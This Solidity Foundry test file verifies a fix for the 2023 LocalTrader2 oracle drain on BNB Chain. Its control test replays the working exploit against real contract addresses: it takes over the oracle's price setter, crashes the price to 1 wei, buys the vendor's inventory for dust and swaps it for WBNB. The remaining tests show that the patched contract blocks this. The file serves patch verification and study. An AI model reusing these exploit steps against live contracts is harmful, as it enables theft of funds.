// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the LocalTrader2 (May 2023) price-oracle drain.
//
// The fix (patch/fix.diff): LCTExchange.buyTokens() reads the oracle once and
// reverts unless that price is at least the LCT/WBNB pool spot
// (reserveWBNB * 1e18 / reserveLCT). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/LCTExchange.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// The oracle implementation behind the proxy is unverified, so this test etches
// only LCTExchange. The same permissionless setter calls still crash slot 3 to
// 1 wei; buyTokens then reverts and the inventory stays put. A quote equal to
// the floored pool spot still sells.
//
// Run offline: _shared/run_poc.sh 2023-05-LocalTrader2_exp --match-path test/LocalTrader2_patch.sol -vv

interface ILCTExchange {
    function buyTokens() external payable returns (uint256 rate, uint256 value);
    function getLivePriceFromInheritance() external view returns (uint256);
}

interface IReserves {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32);
}

ILCTExchange constant LCT_EXCHANGE = ILCTExchange(0xcE3e12bD77DD54E20a18cB1B94667F3E697bea06);
IPancakeRouter constant ROUTER = IPancakeRouter(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));
IERC20 constant LCT = IERC20(0x5C65BAdf7F97345B7B92776b22255c973234EfE7);
IERC20 constant WBNB_TOKEN = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
address constant PROXY = 0x303554d4D8Bd01f18C6fA4A8df3FF57A96071a41;
address constant PAIR = 0x64b266Cd63fF3239E6491d6c2c58A5B8552c8724;

// Slot 3 at the fork block: 0.00002238 BNB per LCT (0x145abff33800).
uint256 constant LIVE_PRICE = 22_380_000_000_000;
// reserveWBNB * 1e18 / reserveLCT at the fork. Below LIVE_PRICE.
uint256 constant POOL_SPOT = 21_709_217_673_836;
// The value storeConstructor writes back into slot 3 (0x2a1766f5d000).
uint256 constant RESET_PRICE = 46_280_000_000_000;

contract LocalTrader2PatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xce3e12bd77dd54e20a18cb1b94667f3e697bea06.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 28_460_897);
        vm.label(address(LCT_EXCHANGE), "LCTExchange");
        vm.label(address(ROUTER), "Router");
        vm.label(address(LCT), "LCT");
        vm.label(address(WBNB_TOKEN), "WBNB");
        vm.label(PROXY, "Proxy");
        vm.label(PAIR, "LCT/WBNB pair");
    }

    function _applyPatch() internal {
        vm.etch(address(LCT_EXCHANGE), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The PoC's two setter calls. Slot 0 becomes the historical attacker address
    /// and slot 3 becomes 1 wei. Same caller as test/LocalTrader2_exp.sol.
    function _crashOracle() internal {
        address slot0Before = address(uint160(uint256(vm.load(PROXY, bytes32(uint256(0))))));
        emit log_named_address("oracle owner before", slot0Before);

        address paramForCall1 = 0x0567F2323251f0Aab15c8dFb1967E4e8A7D42aeE;
        (bool ok1,) = PROXY.call(abi.encodeWithSelector(0xb5863c10, paramForCall1));
        require(ok1, "storeConstructor failed");
        assertEq(address(uint160(uint256(vm.load(PROXY, bytes32(uint256(0)))))), paramForCall1, "slot 0 overwritten");

        vm.roll(28_460_898);
        uint256 priceBefore = uint256(vm.load(PROXY, bytes32(uint256(3))));
        emit log_named_uint("oracle price before crash", priceBefore);
        assertEq(priceBefore, RESET_PRICE, "storeConstructor resets slot 3");

        (bool ok2,) = PROXY.call(abi.encodeWithSelector(0x925d400c, uint256(1)));
        require(ok2, "price setter failed");
        assertEq(uint256(vm.load(PROXY, bytes32(uint256(3)))), 1, "slot 3 crashed to 1");
        vm.roll(28_460_899);
    }

    function _dumpForWbnb() internal {
        vm.roll(28_461_207);
        LCT.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(LCT);
        path[1] = address(WBNB_TOKEN);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            LCT.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }

    /// Control: the unpatched vendor sells its inventory for the dust payment,
    /// and the dump returns the same 383.240638704329950072 WBNB as the PoC.
    function test_vulnerable_priceCrashDrainsPool() public {
        uint256 exchangeBefore = LCT.balanceOf(address(LCT_EXCHANGE));
        emit log_named_decimal_uint("vulnerable: exchange LCT before", exchangeBefore, 18);
        assertEq(WBNB_TOKEN.balanceOf(address(this)), 0);

        _crashOracle();
        uint256 pay = (LCT.balanceOf(address(LCT_EXCHANGE)) / 1 ether) - 1;
        LCT_EXCHANGE.buyTokens{value: pay}();

        uint256 bought = LCT.balanceOf(address(this));
        emit log_named_decimal_uint("vulnerable: LCT bought", bought, 18);
        assertEq(bought, pay * 1 ether, "dust payment buys that many whole LCT");
        assertEq(bought, 32_650_797 ether);
        assertLt(LCT.balanceOf(address(LCT_EXCHANGE)), exchangeBefore, "vendor inventory shipped");

        _dumpForWbnb();
        uint256 profit = WBNB_TOKEN.balanceOf(address(this));
        emit log_named_decimal_uint("vulnerable: attacker WBNB", profit, 18);
        assertEq(profit, 383_240638704329950072);
    }

    /// The same setter calls still crash the oracle. buyTokens reverts, so the
    /// vendor keeps its LCT and the attacker still has no WBNB.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 exchangeBefore = LCT.balanceOf(address(LCT_EXCHANGE));
        uint256 wbnbBefore = WBNB_TOKEN.balanceOf(address(this));
        assertEq(wbnbBefore, 0);

        _crashOracle();
        uint256 pay = (LCT.balanceOf(address(LCT_EXCHANGE)) / 1 ether) - 1;
        emit log_named_uint("patched: buy value wei", pay);

        vm.expectRevert("price below pool");
        LCT_EXCHANGE.buyTokens{value: pay}();

        emit log_named_decimal_uint("patched: exchange LCT after", LCT.balanceOf(address(LCT_EXCHANGE)), 18);
        assertEq(LCT.balanceOf(address(LCT_EXCHANGE)), exchangeBefore, "vendor inventory unchanged");
        assertEq(LCT.balanceOf(address(this)), 0, "attacker received no LCT");
        assertEq(WBNB_TOKEN.balanceOf(address(this)), 0, "attacker received no WBNB");
        assertEq(uint256(vm.load(PROXY, bytes32(uint256(3)))), 1, "oracle is still crashed");
    }

    /// Pay 1 BNB and check the vendor sold `expectedLct` at `price`.
    function _buyOneBnb(uint256 price, uint256 expectedLct) internal {
        uint256 pay = 1 ether;
        uint256 buyerBefore = LCT.balanceOf(address(this));
        uint256 exchangeLctBefore = LCT.balanceOf(address(LCT_EXCHANGE));
        uint256 exchangeBnbBefore = address(LCT_EXCHANGE).balance;
        vm.deal(address(this), pay);
        (uint256 rate, uint256 paid) = LCT_EXCHANGE.buyTokens{value: pay}();
        emit log_named_decimal_uint("honest: LCT received", LCT.balanceOf(address(this)) - buyerBefore, 18);
        assertEq(rate, price, "returned rate is the quoted price");
        assertEq(paid, pay, "returned value is msg.value");
        assertEq(LCT.balanceOf(address(this)) - buyerBefore, expectedLct, "buyer receives the quoted amount");
        assertEq(exchangeLctBefore - LCT.balanceOf(address(LCT_EXCHANGE)), expectedLct, "vendor paid that LCT");
        assertEq(address(LCT_EXCHANGE).balance, exchangeBnbBefore + pay, "vendor kept the BNB");
    }

    /// An honest purchase at the in-force rate still pays 44682 LCT per 1 BNB.
    /// The same buyer then pays the pool spot, which is under that rate, and
    /// the sale still goes through. A stranger who has not taken the oracle
    /// over cannot write the price.
    function test_patched_buyTokensAtLiveRate() public {
        _applyPatch();
        assertEq(uint256(vm.load(PROXY, bytes32(uint256(3)))), LIVE_PRICE);
        assertEq(LCT_EXCHANGE.getLivePriceFromInheritance(), LIVE_PRICE);

        (bool priceOk,) = PROXY.call(abi.encodeWithSelector(0x925d400c, uint256(1)));
        assertFalse(priceOk, "price setter is not open to a stranger");
        assertEq(uint256(vm.load(PROXY, bytes32(uint256(3)))), LIVE_PRICE, "live price unchanged");

        (uint112 reserveLct, uint112 reserveBnb,) = IReserves(PAIR).getReserves();
        uint256 spot = uint256(reserveBnb) * 1e18 / uint256(reserveLct);
        emit log_named_uint("honest: reserve LCT", reserveLct);
        emit log_named_uint("honest: reserve WBNB", reserveBnb);
        emit log_named_uint("honest: pool spot", spot);
        assertEq(spot, POOL_SPOT, "pool spot at the fork");
        assertLt(spot, LIVE_PRICE, "spot is under the old frozen floor");
        assertEq((1 ether / LIVE_PRICE) * 1 ether, 44_682 ether);
        assertEq((1 ether / spot) * 1 ether, 46_063 ether);

        _buyOneBnb(LIVE_PRICE, 44_682 ether);

        // The pool did not move. Quote the floored spot, which a constant floor
        // at 22,380,000,000,000 would reject.
        vm.store(PROXY, bytes32(uint256(3)), bytes32(spot));
        assertEq(LCT_EXCHANGE.getLivePriceFromInheritance(), spot, "oracle now quotes the pool spot");
        _buyOneBnb(spot, 46_063 ether);
    }
}
